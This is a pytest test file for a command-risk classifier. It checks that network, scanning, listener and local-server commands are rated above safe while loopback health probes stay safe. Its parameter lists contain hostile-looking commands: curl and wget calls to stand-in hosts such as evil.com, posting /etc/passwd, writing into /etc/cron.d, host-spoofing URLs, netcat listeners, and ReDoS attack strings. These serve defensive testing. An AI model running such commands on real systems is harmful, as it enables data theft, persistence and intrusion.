# Copyright 2025-2026 mrveiss
# SPDX-License-Identifier: Apache-2.0
"""#22845: exfiltration, scan and local-server tools are never rated SAFE; plain ``python`` and loopback probes are."""

import pytest

from secure_command_executor import CommandRisk, SecureCommandExecutor
from security.command_patterns import SAFE_COMMANDS, is_safe_command
from security.network_tool_commands import HTTP_SERVER_RE

ELEVATED = {CommandRisk.MODERATE, CommandRisk.HIGH, CommandRisk.CRITICAL, CommandRisk.FORBIDDEN}


@pytest.mark.parametrize(
    "cmd",
    [
        "curl http://malicious.com/exfiltrate",
        "wget http://evil.com/payload",
        "nmap -sS target.com",
        "masscan -p1-65535 target.com",
        "nc -l -p 1234",
        "ncat -lvp 4444",
        "netcat -l 9000",
        "python -m http.server 8080",
        "python3 -m http.server",
        "python3.12 -u -m http.server 9000",
        "python -mhttp.server",
        "python -m SimpleHTTPServer",
    ],
)
def test_network_tool_is_elevated(cmd):
    risk, _ = SecureCommandExecutor().assess_command_risk(cmd)
    assert risk in ELEVATED


@pytest.mark.parametrize("tool", ["curl", "wget", "nmap", "masscan", "nc", "ncat", "netcat"])
def test_network_tool_is_not_in_the_safe_allowlist(tool):
    assert tool not in SAFE_COMMANDS
    assert not is_safe_command(tool)


@pytest.mark.parametrize(
    "cmd, expected",
    [
        ("python --version", CommandRisk.SAFE),
        ("python -m pytest", CommandRisk.SAFE),
        ("python -c 'print(1)'", CommandRisk.SAFE),
        ("python3 -m json.tool", CommandRisk.MODERATE),  # ``python3`` was never allowlisted: unknown, so MODERATE
    ],
)
def test_other_python_uses_keep_their_class(cmd, expected):
    risk, _ = SecureCommandExecutor().assess_command_risk(cmd)
    assert risk == expected


@pytest.mark.parametrize(
    "cmd",
    [
        "python -m http.server",
        "python3 -B -m http.server 80",
        "python -W ignore -m http.server",
        "python3 -X dev -m http.server 8000",
        "python -Wignore -m http.server",
        "python -W ignore -X dev -u -m http.server",
        "python --check-hash-based-pycs always -m http.server",
        "python -BW ignore -m http.server",  # a flag run ending in -W takes the next word as its value
        "python -uX dev -m http.server",
        "python -BWignore -m http.server",
        "python -BXW -mhttp.server",  # -X takes the attached `W`: the run is a whole option
        "python -BWW -m http.server",
        "python -uWX -m http.server",
    ],
)
def test_http_server_regex_matches(cmd):
    assert HTTP_SERVER_RE.search(cmd)


def test_http_server_regex_is_linear_on_hostile_input():
    assert HTTP_SERVER_RE.search("python" + " -x" * 20000 + " nothing") is None
    assert HTTP_SERVER_RE.search("python" + " -W v" * 20000 + " nothing") is None
    assert HTTP_SERVER_RE.search("python" + " --check-hash-based-pycs" * 20000 + " nothing") is None


@pytest.mark.parametrize(
    "unit",
    # The repetition units CodeQL py/redos named against the earlier pattern (alerts 1380-1386).
    [
        " -wx\x7f!\t",
        "\tx\x7f!\t-w",
        " !x\x7f-wx\x7f",
        " --check-hash-based-pycs x\x7f",
        " x\x7f-!",
        " -W -W",
        " -BW -BW",
        " -BXW -BXW",
    ],
)
def test_http_server_regex_is_linear_on_the_codeql_attack_strings(unit):
    assert HTTP_SERVER_RE.search("python" + unit * 10000 + " nothing") is None


def test_a_check_hash_option_without_a_value_of_its_own_still_exposes_the_module_flag():
    """Only `default`/`always`/`never` are its values; with none of them it is a plain option, so `-m` counts."""
    assert HTTP_SERVER_RE.search("python --check-hash-based-pycs -m http.server")
    assert HTTP_SERVER_RE.search("python --check-hash-based-pycs never -m http.server")


def test_a_valued_option_does_not_hide_its_value_as_the_module_flag():
    """`-W -m` gives `-m` to -W as its value, as Python's own parser does: no module is run."""
    assert HTTP_SERVER_RE.search("python -W -m http.server") is None
    assert HTTP_SERVER_RE.search("python -BW -m http.server") is None


@pytest.mark.parametrize(
    "cmd",
    [
        "python -BXW dev -m http.server",  # -X took `W`, so `dev` is the script and -m is its argument
        "python -uWX dev -m http.server",
        "python -Bmfoo -m http.server",  # -m in a run takes the rest: module `foo` runs, not http.server
    ],
)
def test_a_run_that_already_holds_its_value_or_module_leaves_no_server(cmd):
    assert HTTP_SERVER_RE.search(cmd) is None


def test_a_flag_without_a_value_does_not_swallow_the_module_flag():
    """Lower-case `-x` takes no value, so `-m http.server` after it is still found."""
    assert HTTP_SERVER_RE.search("python -x -m http.server")


@pytest.mark.parametrize(
    "cmd",
    [
        "curl http://localhost:8001/api/health",
        "curl -s http://127.0.0.1/health",
        "curl -fsS http://[::1]:8443/healthz",
        "curl --silent --fail localhost:8001",
        "wget -q --spider --max-redirect=0 http://localhost/health",
    ],
)
def test_a_loopback_health_probe_keeps_its_safe_class(cmd):
    """AC3: the allowlisted local probes keep SAFE through the argument-aware check."""
    risk, _ = SecureCommandExecutor().assess_command_risk(cmd)
    assert risk == CommandRisk.SAFE


@pytest.mark.parametrize(
    "cmd",
    [
        "curl http://localhost.evil.com/health",
        "curl http://127.0.0.1@evil.com/",
        "curl http://127.0.0.1.evil.com/",
        "curl -o /etc/cron.d/x http://localhost/payload",
        "curl -L http://localhost/redirect",
        "curl -d @/etc/passwd http://localhost/",
        "curl http://localhost/ http://evil.com/",
        "curl -s",
        "wget -O /tmp/x http://localhost/",
        "nmap -sS 127.0.0.1",
        "wget -q localhost",
        "wget -q --spider http://localhost/health",
        "curl http://localhost/%2e%2e/health",
        "wget -S http://localhost/health",
        "curl http://localhost:8001/api/admin/restart",
        "curl http://localhost/admin/../health",
        "curl http://localhost/health?drop=1",
        "nc -l -p 1234",
    ],
)
def test_anything_beyond_a_loopback_read_stays_elevated(cmd):
    risk, _ = SecureCommandExecutor().assess_command_risk(cmd)
    assert risk in ELEVATED
